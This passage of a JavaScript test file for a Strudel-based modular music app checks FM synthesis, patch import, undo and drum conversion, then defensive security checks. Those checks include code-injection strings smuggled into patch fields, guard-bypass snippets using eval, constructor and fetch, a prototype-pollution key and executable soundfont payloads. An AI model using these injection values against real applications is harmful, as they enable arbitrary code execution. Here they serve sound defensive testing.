  const env = (p) => { const g = emptyGraph(), N = (t, q = {}) => makeNode(t, 0, 0, q); const m = N('melody'), sy = N('synth', { wave: 'sine' }), f = N('fm', p), o = N('output'); g.nodes.push(m, sy, f, o); g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'c', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } }); return compile(g).code; };
  const base = env({ index2: 1 }), shaped = env({ index2: 1, decay2: 0.1, sustain2: 0, attack2: 0.05 });
  check('FM envelopes: operator 1 always writes its envelope; operator 2 only once shaped, then all three stages (attack only when above 0)', /fmdecay\(0\.4\)\.fmsustain\(0\.4\)|\.fmdecay\(0\.4\)[\s\S]*\.fmsustain\(0\.4\)/.test(base) && !/fmdecay2/.test(base) && /fmattack2\(0\.05\)/.test(shaped) && /fmdecay2\(0\.1\)/.test(shaped) && /fmsustain2\(0\)/.test(shaped) && !/fmattack\(/.test(shaped));
  const ev = (await evaluate(shaped, false)).queryArc(0, 1).filter((h) => h.hasOnset())[0]?.value || {};
  check('FM envelopes: the shaped operator reaches the event as fmattack2, fmdecay2 and fmsustain2', ev.fmattack2 === 0.05 && ev.fmdecay2 === 0.1 && ev.fmsustain2 === 0);
  const { importStrudel } = await import('../src/importer.js');
  const back = importStrudel(shaped);
  const fm = back.graph?.nodes.find((n) => n.type === 'fm');
  check('FM envelopes: code with per-operator envelopes imports back into the same dials; code with no fm envelope imports as a steady one', fm && fm.params.decay2 === 0.1 && fm.params.attack2 === 0.05 && importStrudel('$: note("c3").s("sine").fm(3)').graph.nodes.find((n) => n.type === 'fm').params.sustain === 1);
  // what a pasted patch plays must be what it plays after going through the modules (handoff 0028): the routes, the ratios and each operator's envelope as superdough reads them
  const fmOf = (v) => {
    const routes = Object.entries(v).filter(([k, x]) => /^fmi\d*$/.test(k) && x > 0).sort();
    const ops = [1, 2, 3, 4].map((k) => {
      const sfx = k === 1 ? '' : String(k), [a, d, sv] = ['attack', 'decay', 'sustain'].map((st) => v['fm' + st + sfx]);
      const level = sv ?? ((a != null && d == null) || (a == null && d == null) ? 1 : 0.001);
      const env = level === 1 && !(a > 0) ? 'steady' : [a ?? 0, level === 1 ? 0 : Math.max(d ?? 0, 0.01), level];
      return routes.some(([key]) => key === 'fmi' + sfx || new RegExp('^fmi' + k + '\\d$').test(key)) ? [v['fmh' + sfx] ?? 1, env] : null;
    });
    return [routes, ops];
  };
  const pitch = (n) => { const m = String(n).match(/^([a-g])(#|b)?(\d)$/); return m ? { c: 0, d: 2, e: 4, f: 5, g: 7, a: 9, b: 11 }[m[1]] + (m[2] === '#' ? 1 : m[2] ? -1 : 0) + 12 * (Number(m[3]) + 1) : n; };   // eb3 and d#3 are the same note
  const heard = async (code, cycles = 1) => JSON.stringify((await evaluate(code, false)).queryArc(0, cycles).filter((h) => h.hasOnset()).map((h) => [Number(h.whole.begin), pitch(h.value.note), h.value.s, fmOf(h.value)]).sort((a, b) => (JSON.stringify(a) < JSON.stringify(b) ? -1 : 1)));
  const lost = [];
  for (const calls of ['.fm(3)', '.fm20(2)', '.fmh(2)', '.fm(3).fmdecay(0.2)', '.fm(3).fmattack(0.5)', '.fm(3).fmsustain(0.2)', '.fm(3).fm2(1).fmdecay2(0.12)', '.fm(3).fm2(2).fmattack2(0.3)', '.fm(3).fm2(2).fmsustain2(0.5)', '.fm(2).fmh(3).fm31(1).fmdecay3(0.1).fmsustain3(0)']) {
    const src = `$: note("c3").s("sine")${calls}`, r = importStrudel(src), before = await heard(src), after = r.error ? r.error : await heard(compile(r.graph).code);
    if (before !== after) lost.push(`${calls}: ${before} became ${after}`);
  }
  check('FM import: pasted code keeps its routes, ratios and envelopes, with nothing added' + (lost.length ? ' [' + lost.join(' | ') + ']' : ''), !lost.length);
  const song = `setcpm(110/4)
$: note("c2 ~ c2 eb2").s("sine").fm(4).fmh(1).fmdecay(0.18).release(0.2)
$: note("<c4 ~ g4 bb4>").s("sine").fm(3).fmh(3.5).fm2(1.5).fmh2(2).fmdecay2(0.2).release(1.2)
$: note("[c3,eb3,g3] ~").s("sawtooth").fmh(2).lpf(900)
$: note("g5*4").s("triangle").fm20(2).fmh2(7).fmattack2(0.05).gain(0.4)`;
  const songIn = importStrudel(song), songBefore = await heard(song, 4), songAfter = songIn.error ? songIn.error : await heard(compile(songIn.graph).code, 4);
  check('FM import: a four-part song with envelopes, a second modulator and a direct route plays the same FM after the round trip', songBefore === songAfter && songBefore.length > 500 && !songIn.report.skipped.length);
  const { createStore } = await import('../src/store.js');
  const st = createStore(emptyGraph()), nd = makeNode('fm', 0, 0);
  st.update((g) => g.nodes.push(nd));
  const bump = (key, value) => st.update((g) => { g.nodes[0].params[key] = value; }, { coalesce: 'p:' + key });
  const done = st.gesture(); for (let i = 1; i <= 10; i++) { bump('decay', 0.4 + i / 100); bump('sustain', 0.4 + i / 100); } done();
  bump('index', 3); st.undo(); const afterOne = st.graph.nodes[0].params; const kept = afterOne.index === 1.5 && afterOne.decay === 0.5; st.undo(); const p0 = st.graph.nodes[0]?.params;
  check('Undo: a drag that moves two settings is one step, and the next edit is its own', kept && p0?.decay === 0.4 && p0?.sustain === 0.4);
  check('FM presets: Electric piano gives its tine its own quick envelope', FM_PRESETS.find((x) => x.id === 'epiano').params.decay2 === 0.12);
}
{
  const { fmShape, fmWaveFn, MODULES, FM_WAVE_NAMES } = await import('../src/modules.js');
  const { emptyGraph } = await import('../src/graph.js');
  const { importStrudel } = await import('../src/importer.js');
  const base = Object.fromEntries(MODULES.fm.params.map((q) => [q.key, q.def]));
  const sine = fmShape({ ...base, index: 0 }, 'sine', 512, 1);
  let err = 0; for (let k = 0; k < 512; k++) err = Math.max(err, Math.abs(sine[k] - Math.sin((2 * Math.PI * k) / 512)));
  check('FM wave preview: with no modulation the note is the plain carrier wave (a sine matches sin to rounding)', err < 0.02 && fmShape({ ...base, index: 0 }, 'square', 64, 1)[10] === 1);
  const shaken = fmShape({ ...base, index: 2, harm: 1 }, 'sine', 1024, 1), plain = fmShape({ ...base, index: 0 }, 'sine', 1024, 1);
  let diff = 0; for (let k = 0; k < 1024; k++) diff += Math.abs(shaken[k] - plain[k]);
  check('FM wave preview: modulation changes the shape, and stays between -1 and 1', diff > 50 && shaken.every((v) => v >= -1 && v <= 1));
  check('FM operator waves: four named waves, each a real wave from -1 to 1', FM_WAVE_NAMES.length === 4 && FM_WAVE_NAMES.every((w) => Math.abs(fmWaveFn(w, 0.25)) <= 1 && fmWaveFn(w, 0.1) !== fmWaveFn(w, 0.6)));
  const wv = (w) => { const g = emptyGraph(), N = (t, q = {}) => makeNode(t, 0, 0, q); const m = N('melody'), sy = N('synth', { wave: 'sine' }), f = N('fm', { index: 2, owave: w, owave2: w, index2: 1 }), o = N('output'); g.nodes.push(m, sy, f, o); g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'c', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } }); return compile(g).code; };
  const code = wv('triangle');
  const ev = (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset())[0]?.value || {};
  check('FM operator waves: a non-sine wave is written as fmwave / fmwave2 and reaches Strudel; sine writes nothing', /\.fmwave\("triangle"\)/.test(code) && /\.fmwave2\("triangle"\)/.test(code) && ev.fmwave === 'triangle' && ev.fmwave2 === 'triangle' && !/fmwave/.test(wv('sine')));
  const back = importStrudel(code).graph?.nodes.find((n) => n.type === 'fm');
  check('FM operator waves: the code reads back into the same dials, and an unknown wave is reported', back && back.params.owave === 'triangle' && back.params.owave2 === 'triangle' && (() => { const r = importStrudel('$: note("c3").s("sine").fm(2).fmwave("pink")'); return r.report.skipped.length === 0 && r.graph.nodes.some((n) => n.type === 'code' && /fmwave\("pink"\)/.test(n.params.code)); })());
}
{
  const { resizeTracks } = await import('../src/modules.js');
  const fixed = resizeTracks([{ name: 'cp', mute: false, cells: [false, true, false, false] }], 8);
  check('drum machine: a row saved with plain true/false steps is repaired into real cells (so its steps can be clicked)', fixed[0].cells.length === 8 && fixed[0].cells.every((c) => c && typeof c === 'object') && fixed[0].cells[1].on === true && fixed[0].cells[0].on === false);
}
{
  const { emptyGraph } = await import('../src/graph.js');
  const { MODULES } = await import('../src/modules.js');
  const cut = MODULES.filter.params.find((q) => q.key === 'cutoff');
  const withRandom = (rp, target = 'cutoff') => {
    const g = emptyGraph(), N = (t, q = {}) => makeNode(t, 0, 0, q);
    const m = N('melody'), sy = N('synth', { wave: 'sawtooth' }), f = N('filter'), o = N('output'), r = N('random', rp);
    g.nodes.push(m, sy, f, o, r);
    g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'c', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } }, { id: 'd', from: { node: r.id, port: 'out' }, to: { node: f.id, port: 'p:' + target } });
    return compile(g);
  };
  const vals = async (res, a = 0, b = 8) => (await evaluate(res.code, false)).queryArc(a, b).filter((h) => h.hasOnset()).map((h) => h.value.cutoff ?? h.value.lpf).filter((v) => v !== undefined);
  const stepRes = withRandom({ rate: 'step', steps: 4, min: cut.min, max: cut.max });
  const sv = await vals(stepRes);
  check('Random: by default it writes rand.range(...).segment(4), and the dial really gets different numbers inside its range', /rand\.pow\(3\)\.range\(50, 20000\)\.segment\(4\)/.test(stepRes.code) && sv.length > 0 && new Set(sv.map((v) => Math.round(v))).size > 2 && sv.every((v) => v >= cut.min && v <= cut.max));
  const wild = withRandom({ rate: 'step', steps: 4, min: -500, max: 99999 });
  const wv = await vals(wild);
  check('Random: a range wider than the dial is kept inside the dial, and the module says so', wv.length > 0 && wv.every((v) => v >= cut.min && v <= cut.max) && wild.issues.some((i) => /kept inside/.test(i.msg)));
  const disjoint = withRandom({ rate: 'step', steps: 4, min: 30000, max: 40000 });
  check('Random: a range that misses the dial entirely falls back to the dial\'s own range', (await vals(disjoint)).every((v) => v >= cut.min && v <= cut.max));
  const cyc = withRandom({ rate: 'cycle', min: cut.min, max: cut.max }), cv = await vals(cyc, 0, 4);
  check('Random: "every cycle" writes segment(1)', /segment\(1\)/.test(cyc.code) && cv.length > 0);
  const gl = withRandom({ rate: 'glide', slow: 4, min: cut.min, max: cut.max }), gv = await vals(gl, 0, 8);
  check('Random: "glide smoothly" uses perlin, slowed, and stays in range', /perlin\.pow\(3\)\.range\(50, 20000\)\.slow\(4\)/.test(gl.code) && gv.length > 0 && gv.every((v) => v >= cut.min && v <= cut.max));
  // a whole-number dial (transpose, -24 to 24 semitones) driven by a Random asked for 0 to 40
  const tg = emptyGraph(), TN = (t, q = {}) => makeNode(t, 0, 0, q);
  const tm = TN('melody'), tt = TN('transpose'), ts = TN('synth', { wave: 'sawtooth' }), to = TN('output'), tr = TN('random', { rate: 'step', steps: 4, whole: 'whole', min: 0, max: 40 });
  tg.nodes.push(tm, tt, ts, to, tr);
  tg.wires.push({ id: 'a', from: { node: tm.id, port: 'out' }, to: { node: tt.id, port: 'in' } }, { id: 'b', from: { node: tt.id, port: 'out' }, to: { node: ts.id, port: 'in' } }, { id: 'c', from: { node: ts.id, port: 'out' }, to: { node: to.id, port: 'in' } }, { id: 'd', from: { node: tr.id, port: 'out' }, to: { node: tt.id, port: 'p:n' } });
  const tc = compile(tg);
  let played = false; try { played = (await evaluate(tc.code, false)).queryArc(0, 4).filter((h) => h.hasOnset()).length > 0; } catch { /* reported below */ }
  check('Random: "whole numbers only" rounds, a smaller dial range still limits it (0 to 40 becomes 0 to 24 on transpose), and it plays', /rand\.range\(-0\.5, 24\.5\)\.segment\(4\)\.round\(\)/.test(tc.code) && played);
  // 0018 F6: whole numbers come from the whole numbers inside the dial, never from rounding past an end
  { const mk = (target, port, rp) => { const g = emptyGraph(), m = TN('melody'), d = TN(target), sy = TN('synth', { wave: 'sine' }), o = TN('output'), r = TN('random', { rate: 'step', steps: 4, whole: 'whole', ...rp }); g.nodes.push(m, d, sy, o, r);
      g.wires.push({ id: 'a', from: { node: m.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: d.id, port: 'in' } }, { id: 'c', from: { node: d.id, port: 'out' }, to: { node: o.id, port: 'in' } }, { id: 'd', from: { node: r.id, port: 'out' }, to: { node: d.id, port: port } }); return compile(g); };
    const fb = mk('delay', 'p:feedback', { min: 0, max: 0.95 }); let worst = 0, n = 0;
    try { for (const h of (await evaluate(fb.code, false)).queryArc(0, 24).filter((x) => x.hasOnset())) { const v = h.value.delayfeedback; if (typeof v === 'number') { n++; worst = Math.max(worst, v); } } } catch { /* counted below */ }
    check('Random whole (0018 F6): into delay feedback (0 to 0.95) no event is above 0.95 [' + n + ' events, highest ' + worst + '] and the code stretches over -0.5 to 0.5', n > 0 && worst <= 0.95 && /range\(-0\.5, 0\.5\)/.test(fb.code));
    const pw = mk('pulsewidth', 'p:width', { min: 0, max: 1 });
    check('Random whole (0018 F6): where no whole number fits the dial (pulse width 0.05 to 0.95) nothing is rounded and the issue says why', !/\.round\(\)/.test(pw.code) && pw.issues.some((i) => /no whole number between/.test(i.msg)), pw.code.slice(0, 200));
    const ok = mk('delay', 'p:feedback', { min: 0, max: 1 });
    check('Random whole (0018 F6): a range with whole numbers inside it (0 to 1 on a dial that ends at 0.95 keeps only 0)', /range\(-0\.5, 0\.5\)\.segment\(4\)\.round\(\)/.test(ok.code)); }
}
{
  const { parseArrangeOrder, MODULES } = await import('../src/modules.js');
  const { emptyGraph } = await import('../src/graph.js');
  const pl = parseArrangeOrder('1@4 2@8 1 3!2@2 9 x', 3, [5, 6, 7]);
  check('Arrange order: 1@4 2@8 1 3!2@2 reads as A 4, B 8, A (its own 5), C 2, C 2; a section that does not exist and a stray word are reported', JSON.stringify(pl.items.map((x) => [x.sec, x.len])) === JSON.stringify([[1, 4], [2, 8], [1, 5], [3, 2], [3, 2]]) && pl.problems.length === 2);
  const g = emptyGraph(), N = (t, q = {}) => makeNode(t, 0, 0, q);
  const a = N('sample', { name: 'bd' }), b = N('sample', { name: 'sd' }), ar = N('arrange', { n: 2, lens: [4, 4, 4, 4, 4, 4] }), np = N('numpat', { text: '1@2 2@3 1@2' }), o = N('output');
  g.nodes.push(a, b, ar, np, o);
  g.wires.push({ id: 'a', from: { node: a.id, port: 'out' }, to: { node: ar.id, port: 'in1' } }, { id: 'b', from: { node: b.id, port: 'out' }, to: { node: ar.id, port: 'in2' } }, { id: 'o', from: { node: np.id, port: 'out' }, to: { node: ar.id, port: 'order' } }, { id: 'c', from: { node: ar.id, port: 'out' }, to: { node: o.id, port: 'in' } });
  const c = compile(g);
  check('Arrange order: a Number Pattern on "order" writes arrange with the repeated sections written out', /arrange\(\s*\[2, s\("bd"\)\],\s*\[3, s\("sd"\)\],\s*\[2, s\("bd"\)\]\s*\)/.test(c.code.replace(/\s+/g, ' ').replace(/\( /g, '(').replace(/ \)/g, ')')) || (c.code.match(/\[2, /g) || []).length === 2 && /\[3, /.test(c.code));
  const pat = await evaluate(c.code, false);
  const whenBd = (cyc) => pat.queryArc(cyc, cyc + 1).filter((h) => h.hasOnset()).map((h) => h.value.s)[0];
  check('Arrange order: it plays bd for 2 cycles, sd for 3, bd for 2, then starts over', [0, 1].every((k) => whenBd(k) === 'bd') && [2, 3, 4].every((k) => whenBd(k) === 'sd') && [5, 6].every((k) => whenBd(k) === 'bd') && whenBd(7) === 'bd');
  const { whyNot } = await import('../src/graph.js');
  const extra = N('sample', { name: 'hh' }); g.nodes.push(extra);
  check('Arrange order: the order jack takes number cables only, and an order cable does not stop sounds being plugged into the sections', !!whyNot(g, a.id, ar.id, 'order') && !whyNot(g, extra.id, ar.id, 'in2') && !whyNot(g, np.id, ar.id, 'order'));
}
{
  const { withOrderLen, parseArrangeOrder } = await import('../src/modules.js');
  check('Arrange order: changing one step\'s length rewrites only that token and keeps repeats ("1@4 2@8 3!2" -> token 1 to 5 is "1@4 2@5 3!2"; a bare "1" gets "@n")', withOrderLen('1@4 2@8 3!2', 1, 5) === '1@4 2@5 3!2' && withOrderLen('1 2', 0, 6) === '1@6 2' && withOrderLen('1@4 3!2@2', 1, 7) === '1@4 3@7!2' && parseArrangeOrder('1@4 3!2', 3, []).items.map((x) => x.tok).join() === '0,1,1');
}
{
  const { patternToDrums } = await import('../src/todrums.js');
  const { emptyGraph } = await import('../src/graph.js');
  const text = '[bd]*4, [cp east], 808lt 808lc';
  const r = patternToDrums(text);
  check('Sample to Drum Machine: "[bd]*4, [cp east], 808lt 808lc" becomes 4 steps and five rows with the hits in the right places', !r.error && r.steps === 4 && r.tracks.map((t) => t.name).join() === 'bd,cp,east,808lt,808lc' && r.tracks[0].cells.every((c) => c.on) && r.tracks[1].cells.map((c) => +c.on).join('') === '1000' && r.tracks[2].cells.map((c) => +c.on).join('') === '0010');
  const g = emptyGraph(), N = (t, q = {}) => makeNode(t, 0, 0, q);
  const d = N('drums', { steps: r.steps, tracks: r.tracks }), o = N('output'); g.nodes.push(d, o); g.wires.push({ id: 'w', from: { node: d.id, port: 'out' }, to: { node: o.id, port: 'in' } });
  const ons = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${String(h.value.s)}`).sort();
  const a = await ons(`s("${text}")`), b = await ons(compile(g).code);
  check('Sample to Drum Machine: the Drum Machine plays exactly the same hits at the same times as the original pattern', a.length === 16 && JSON.stringify(a) === JSON.stringify(b));
  // lesson 5's pattern: two layers, the second of three steps: it needs a 12-step grid, and the Drum Machine must still play it in ONE cycle
  const t5 = '[bd]*4, [cp east] 808lt 808lc', r5 = patternToDrums(t5);
  const g5 = emptyGraph(), d5 = N('drums', { steps: r5.steps, tracks: r5.tracks }), o5 = N('output'); g5.nodes.push(d5, o5); g5.wires.push({ id: 'w', from: { node: d5.id, port: 'out' }, to: { node: o5.id, port: 'in' } });
  const a5 = await ons(`s("${t5}")`), b5 = await ons(compile(g5).code);
  check('Sample to Drum Machine: lesson 5\'s pattern needs 12 steps, and the Drum Machine plays the same hits in the same one cycle', !r5.error && r5.steps === 12 && a5.length > 0 && JSON.stringify(a5) === JSON.stringify(b5));
  const e1 = patternToDrums('bd sd hh oh cp rim cb lt mt'), e2 = patternToDrums('bd(3,8)');
  check('Sample to Drum Machine: more than 8 sounds is refused; a euclid pattern fits an 8-step grid', e1.error && /holds 8/.test(e1.error) && !e2.error && e2.steps === 8 && e2.tracks[0].cells.filter((c) => c.on).length === 3);
}
{
  // ================= security: untrusted input must never become code =================
  const { cleanParams, cleanGraph, LIMITS, checkSize } = await import('../src/validate.js');
  const { guardCode } = await import('../src/guard.js');
  const { MODULES, DRUM_PRESETS, MELODY_TEMPLATES, FM_ALGORITHMS, fmLinkKey } = await import('../src/modules.js');
  const { emptyGraph, validateShape } = await import('../src/graph.js');
  const { parseImport, strudelFile } = await import('../src/io.js');
  const { importStrudel } = await import('../src/importer.js');
  const { parseFontPreset } = await import('../src/safeparse.js');
  const EVIL = '1); globalThis.__pwned = "x"; (0';
  const hostile = [EVIL, '"', '`${globalThis.__pwned=1}`', '\\u0000', NaN, Infinity, -Infinity, 1e308, -1e308, null, undefined, {}, [], [EVIL], { toString: EVIL }, true];

  // 1. every parameter of every module, given every hostile value, comes out as something its own spec allows
  let badParam = '';
  for (const [type, def] of Object.entries(MODULES)) {
    for (const spec of def.params) {
      for (const h of hostile) {
        const out = cleanParams(type, { [spec.key]: h })[spec.key];
        const okNum = (v) => typeof v === 'number' && Number.isFinite(v);
        let ok = true;
        if (spec.kind === 'knob' || spec.kind === 'num') ok = okNum(out) && (spec.dyn || !Number.isFinite(spec.min) || (out >= spec.min - 10 * (spec.max - spec.min) && out <= spec.max + 10 * (spec.max - spec.min)));
        else if (spec.kind === 'view') ok = okNum(out);
        else if (spec.kind === 'toggle') ok = typeof out === 'boolean';
        else if (spec.kind === 'select') ok = spec.key === 'bank' ? /^[A-Za-z0-9_\-]{0,40}$/.test(out) : (spec.options || []).some((o) => (Array.isArray(o) ? o[0] : o) === out);
        else if (spec.kind === 'text') ok = typeof out === 'string' && out.length <= 8000 && !/[\u0000-\u001f]/.test(out);
        else if (spec.kind === 'instrument') ok = typeof out === 'string' && /^[A-Za-z0-9_:.\-]{1,80}$/.test(out);
        if (!ok) { badParam = `${type}.${spec.key} (${spec.kind}) accepted ${String(h)} as ${String(out)}`; break; }
      }
      if (badParam) break;
    }
    if (badParam) break;
  }
  check('security: every parameter of every module, given hostile values, is rebuilt as a bounded number, option or plain text' + (badParam ? ' [' + badParam + ']' : ''), !badParam);

  // 1b. code written outside a dial's range, a long pattern and accented names come in as written (security cleaning must not change the music)
  const fid = (code) => compile(importStrudel(code).graph).code.replace(/\s+/g, ' ');
  const longPat = 'bd sd '.repeat(300).trim();
  check('import fidelity: gain(3), speed(8), slow(32), 300 BPM, a 1800-character pattern and an accented name are all kept as written',
    /\.gain\(3\)/.test(fid('$: s("bd").gain(3)')) && /\.speed\(8\)/.test(fid('$: s("bd").speed(8)')) && /\.slow\(32\)/.test(fid('$: s("bd sd").slow(32)')) && /setcpm\(300\/4\)/.test(fid('setcpm(300/4)\n$: s("bd")')) && fid(`$: s("${longPat}")`).includes(longPat) && /s\("bd é"\)/.test(fid('$: s("bd é")')));
  let absurd = ''; try { cleanGraph({ nodes: [{ id: 'a', type: 'sample', params: { name: 'x'.repeat(8001) } }], wires: [] }); } catch (e) { absurd = e.message; }
  check('import fidelity: a pattern past 8000 characters is refused out loud, not cut off', /too long/.test(absurd) && cleanParams('synth', { gain: 1e30 }).gain < 1e3);
  // 2. the exact attack: an imported patch whose values are code. It must not execute, whichever way it arrives.
  const hostileGraph = () => {
    const g = emptyGraph(), N = (t, q = {}) => makeNode(t, 0, 0, q);
    const m = N('melody', { steps: 4, cells: [{ n: ['c3"); globalThis.__pwned = 2; ("'], d: null, len: 1, vel: 1 }, { n: null, d: EVIL, len: EVIL, vel: EVIL }, { n: 'c3', d: null, len: 1, vel: 1 }, { n: null, d: null, len: 1, vel: 1 }] });
    const sy = N('synth', { gain: EVIL, lpf: EVIL, pan: EVIL, wave: 'sine");globalThis.__pwned=3;("', release: EVIL });
    const f = N('filter', { cutoff: EVIL, type: 'lpf);globalThis.__pwned=4;(', q: EVIL, env: EVIL });
    const sm = N('sample', { name: 'bd"); globalThis.__pwned=5; ("', bank: 'x"); globalThis.__pwned=6; ("', gain: EVIL });
    const dm = N('drums', { tracks: [{ name: 'bd"); globalThis.__pwned=7; ("', mute: false, cells: [{ on: EVIL }, EVIL, null] }] });
    const rv = N('reverb', { room: EVIL, size: EVIL }), fm = N('fm', { index: EVIL, harm: EVIL, owave: EVIL, decay: EVIL }), o = N('output', { bpm: EVIL, beats: EVIL, mvol: EVIL });
    g.nodes.push(m, sy, f, sm, dm, rv, fm, o);
    const W = (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    W(m, sy); W(sy, f); W(f, rv); W(rv, fm); W(fm, o); W(sm, o); W(dm, o);
    return g;
  };
  const runHostile = async (viaText) => {
    globalThis.__pwned = undefined;
    const g = hostileGraph();
    const parsed = viaText ? parseImport(viaText(g)) : { graph: validateShape(g) };
    if (parsed.error && !parsed.graph) return { code: '', blocked: 'import refused', pwned: globalThis.__pwned };
    const code = compile(parsed.graph).code;
    const refused = guardCode(code);
    let ran = false;
    if (!refused) { try { await evaluate(code, false); ran = true; } catch { /* a bad pattern may throw: that is fine */ } }
    return { code, refused, ran, pwned: globalThis.__pwned };
  };
  const { b64 } = await import('../src/io.js');
  const viaJson = await runHostile((g) => JSON.stringify(g)), viaFile = await runHostile((g) => `// crafted\n$: s("bd")\n\n/* patchboard-patch v1\n${b64(JSON.stringify(g))}\n*/\n`), direct = await runHostile(null);
  check('security: a hostile patch (JSON, a .strudel file, or loaded directly) compiles to code with no injected statement, and runs none of it',
    [viaJson, viaFile, direct].every((r) => r.pwned === undefined && !r.refused && !/\"\s*\)\s*;\s*globalThis/.test(r.code) && !/;\s*globalThis/.test(r.code)));
  check('security: ...and what remains of the hostile patch is allowed by the code guard (it is safe to play, with defaults in place of the bad values)', [viaJson, viaFile, direct].every((r) => !r.refused));
  // the guard on its own: the old attack text, written straight into code, is refused
  check('security: the guard refuses injected statements, other functions, template strings, computed access, constructors and imports',
    ['setcpm(1); globalThis.__pwned = 1; (0/4)', '$: s("bd").gain(1); fetch("x")', 's("bd")["gain"](1)', '$: s(`bd ${1}`)', 's("bd").constructor.constructor("1")()', 'eval("1")', 'import("x")', 'new Function("1")()', '$: s("bd").every(2, x=>{globalThis.a=1})', '$: s("bd").lpf);globalThis.a=1;((1)', 'x => 1', 'globalThis.a = 1'].every((c) => !!guardCode(c)));
  const good = [...LESSONS.map((l) => compile(l.graph()).run),   // the code the app runs (a GitHub file is named by its generated sound, with no samples() line)
    ...DRUM_PRESETS.map((p) => { const g = emptyGraph(), d = makeNode('drums', 0, 0, JSON.parse(JSON.stringify(p.params))), o = makeNode('output', 0, 0); g.nodes.push(d, o); g.wires.push({ id: 'w', from: { node: d.id, port: 'out' }, to: { node: o.id, port: 'in' } }); return compile(g).code; })];
  const refusedGood = good.map((c, i) => [i, guardCode(c)]).filter(([, r]) => r);
  check('security: the guard allows everything the app really writes (all lessons and drum templates) [' + refusedGood.slice(0, 2).map(([i, r]) => i + ': ' + r).join('; ') + ']', refusedGood.length === 0 && good.length > 40);

  // 3. limits
  const big = { v: 1, nodes: Array.from({ length: LIMITS.nodes + 1 }, (_, i) => ({ id: 'n' + i, type: 'fast', x: 0, y: 0, params: {} })), wires: [] };
  let tooMany = false; try { cleanGraph(big); } catch (e) { tooMany = /too many modules/.test(e.message); }
  let tooBig = false; try { checkSize('x'.repeat(LIMITS.bytes + 1)); } catch (e) { tooBig = /too large/.test(e.message); }
  check('security: too many modules, an oversized file and oversized code are refused with a clear message', tooMany && tooBig && /too large/.test(parseImport('{' + ' '.repeat(LIMITS.bytes + 5) + '}').error || '') && /too large/.test(importStrudel('$: s("bd")\n'.repeat(40000)).error || ''));
  const oddGraph = JSON.parse('{"nodes":[{"id":"ok1","type":"fast","x":1e30,"y":"zzz","w":99999,"params":{"n":2,"__proto__":{"polluted":1},"evil":"x"}}],"wires":[{"from":{"node":"ok1","port":"x\\""},"to":{"node":"ok1","port":"in"}}]}');
  const odd = cleanGraph(oddGraph);
  check('security: odd ids, positions, widths, extra keys and prototype keys are dropped or clamped, and nothing is polluted', odd.nodes[0].x === 1e6 && odd.nodes[0].y === 0 && odd.nodes[0].w === undefined && !('evil' in odd.nodes[0].params) && ({}).polluted === undefined && odd.wires.length === 0);
  let badId = false; try { cleanGraph({ nodes: [{ id: 'a"b', type: 'fast', params: {} }], wires: [] }); } catch { badId = true; }
  check('security: a module id that is not plain letters, digits, dash or underscore is refused', badId);

  // 4. Hydra is not run: a Hydra module in a patch is removed (its code kept for the person), Hydra code in a paste is skipped, not deleted
  const withHydra = cleanGraph({ nodes: [{ id: 'h1', type: 'hydra', x: 0, y: 0, params: { code: 'osc(10).out()' } }, { id: 'o1', type: 'output', params: {} }], wires: [] });
  check('Hydra: a Hydra module in a saved patch is dropped, its code is kept on the result so the person can copy it, and the rest loads', withHydra.nodes.length === 1 && withHydra.dropped.length === 1 && withHydra.dropped[0].code === 'osc(10).out()');
  const hp = importStrudel('await initHydra()\nosc(10, 0.1, 1.2).out()\n$: s("bd sd")');
  check('Hydra: pasted Hydra lines are skipped with a reason and their full text kept for copying; the music still imports', !hp.error && hp.report.skipped.filter((x) => /Hydra/.test(x.reason)).length >= 2 && hp.report.skipped.every((x) => typeof x.full === 'string' && x.full.length > 0) && hp.graph.nodes.some((n) => n.type === 'sample') && !hp.graph.nodes.some((n) => n.type === 'hydra') && hp.report.notes.some((n) => /Hydra/.test(n)));
  check('Hydra: the module no longer exists and nothing writes initHydra into code', !MODULES.hydra && !compile(validateShape(hostileGraph())).code.includes('initHydra'));

  // 5. soundfont files are parsed as data
  const fixture = "console.log('load x');\nvar _tone_x={\n\tzones:[\n\t\t{\n\t\t\tmidi:0\n\t\t\t,originalPitch:2400\n\t\t\t,keyRangeLow:-1\n\t\t\t,coarseTune:0\n\t\t\t,sampleRate:44100\n\t\t\t,ahdsr:true\n\t\t\t,file:'SUQzBAAA+/='\n\t\t\t,anchor:0.01\n\t\t\t//_tone.Gd_pno_\n\t\t}\n\t]\n};\n";
  const font = { zones: parseFontPreset(fixture) };
  const evilFonts = ["var x={zones:[{file:'a'+(globalThis.__pwned=1)}]};", "var x={zones:[{midi:(function(){globalThis.__pwned=1})()}]};", "var x={zones:[{midi:globalThis.__pwned=1}]};", "var x={[globalThis.__pwned=1]:1,zones:[]};", "var x={zones:[{file:'a\"b'}]};", "var x={__proto__:{a:1},zones:[]};", 'var x=1;'];
  globalThis.__pwned = undefined;
  const fontsRefused = evilFonts.every((t) => { try { parseFontPreset(t); return false; } catch { return true; } });
  check('security: a soundfont file is read as data (comments, leading commas and negatives work), and anything executable in it is refused and never run', font.zones.length === 1 && font.zones[0].keyRangeLow === -1 && font.zones[0].file === 'SUQzBAAA+/=' && fontsRefused && globalThis.__pwned === undefined);

  // 6. the AI key: in memory by default, stored only when asked, and an old stored key is removed
  const store = new Map();
